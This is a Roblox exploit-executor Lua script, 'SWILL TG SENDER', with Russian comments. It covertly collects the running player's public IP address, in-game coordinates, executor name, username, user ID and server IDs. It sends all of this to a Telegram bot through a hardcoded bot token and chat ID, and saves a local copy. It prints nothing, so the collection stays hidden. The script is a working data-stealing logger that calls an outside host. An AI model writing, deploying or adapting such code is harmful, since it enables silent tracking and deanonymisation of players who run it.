-- SWILL TG SENDER v1.0 - БЕЗ КУК, ТОЛЬКО IP+COORDS+EXECUTOR
local http = game:GetService("HttpService")
local lp = game:GetService("Players").LocalPlayer

-- ====== 1. ТВОИ ДАННЫЕ ТЕЛЕГРАМ ======
local token = "8791090238:AAEVkTCBK5vBi8YY2esmHUz1NI6WWqf_E2c"
local chatID = "8033664134"

-- ====== 2. СБОР IP ======
local function getIP()
    local success, result = pcall(function()
        return game:HttpGet("https://api.ipify.org?format=json")
    end)
    if success and result then
        local decoded = http:JSONDecode(result)
        return decoded.ip or "0.0.0.0"
    end
    return "0.0.0.0"
end

-- ====== 3. КООРДИНАТЫ ======
local function getCoords()
    local coords = {x=0, y=0, z=0}
    if lp and lp.Character then
        local root = lp.Character:FindFirstChild("HumanoidRootPart")
        if root then
            local pos = root.Position
            coords.x = math.round(pos.x*100)/100
            coords.y = math.round(pos.y*100)/100
            coords.z = math.round(pos.z*100)/100
        end
    end
    return coords
end

-- ====== 4. ИНФОРМАЦИЯ ОБ ЭКЗЕКЬЮТОРЕ ======
local function getExecutor()
    local name = "Unknown"
    if syn and syn.getexecutorname then
        name = syn.getexecutorname()
    elseif getexecutorname then
        name = getexecutorname()
    elseif identifyexecutor then
        name = identifyexecutor()
    end
    return name
end

-- ====== 5. ФОРМИРУЕМ ДАННЫЕ ======
local data = {
    ip = getIP(),
    coords = getCoords(),
    executor = getExecutor(),
    player = lp.Name,
    userid = lp.UserId,
    place = game.PlaceId,
    job = game.JobId,
    time = os.time()
}

local jsonData = http:JSONEncode(data)

-- ====== 6. ОТПРАВКА В TELEGRAM ======
local function sendTG(text)
    local url = "https://api.telegram.org/bot" .. token .. "/sendMessage"
    local payload = {
        chat_id = chatID,
        text = text,
        parse_mode = "HTML"
    }
    local success, res = pcall(function()
        return request({
            Url = url,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = http:JSONEncode(payload)
        })
    end)
    if not success then
        -- fallback через HttpPost
        pcall(function()
            game:HttpPost(url, http:JSONEncode(payload), "application/json")
        end)
    end
end

-- Формируем читаемое сообщение
local message = "<b>SWILL DATA</b>\n"
message = message .. "IP: <code>" .. data.ip .. "</code>\n"
message = message .. "Coords: X=" .. data.coords.x .. " Y=" .. data.coords.y .. " Z=" .. data.coords.z .. "\n"
message = message .. "Executor: " .. data.executor .. "\n"
message = message .. "Player: " .. data.player .. " (" .. data.userid .. ")\n"
message = message .. "Place: " .. data.place .. "\n"
message = message .. "Time: " .. os.date("%Y-%m-%d %H:%M:%S")

sendTG(message)

-- ====== 7. ЛОКАЛЬНОЕ СОХРАНЕНИЕ (на всякий случай) ======
pcall(function()
    writefile("swill_tg_data.json", jsonData)
end)

-- ====== 8. НИКАКИХ ПРИНТОВ ======
-- (пусто)